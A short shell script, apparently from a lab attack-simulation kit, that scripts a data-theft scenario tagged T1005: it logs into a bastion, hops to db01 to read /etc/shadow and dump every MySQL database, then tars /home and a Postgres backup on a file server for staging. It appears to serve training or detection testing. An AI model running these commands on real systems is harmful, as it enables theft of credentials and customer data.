#!/bin/sh
# Data theft: reach db01 and the file server through the bastion, then dump the database and collect
# files to stage for exfiltration (T1005).
STEP_TOTAL=3; . /lab/attacks/lib.sh
use_ip
step "Logging in to the bastion jump host"
break_in bastion "id"
step "Reaching db01 and dumping the customer database"
hop db01 "sudo /usr/bin/cat /etc/shadow > /dev/null; sudo /usr/local/bin/mysqldump --all-databases > /tmp/all.sql; echo dumped"
step "Collecting files from the file server"
hop files01 "sudo /usr/local/bin/pg_dump backups > /tmp/b.sql 2>/dev/null; tar czf /tmp/share.tgz /home 2>/dev/null; echo collected"
say "database dumped on db01 and files staged on files01"
done_attack "data theft finished"
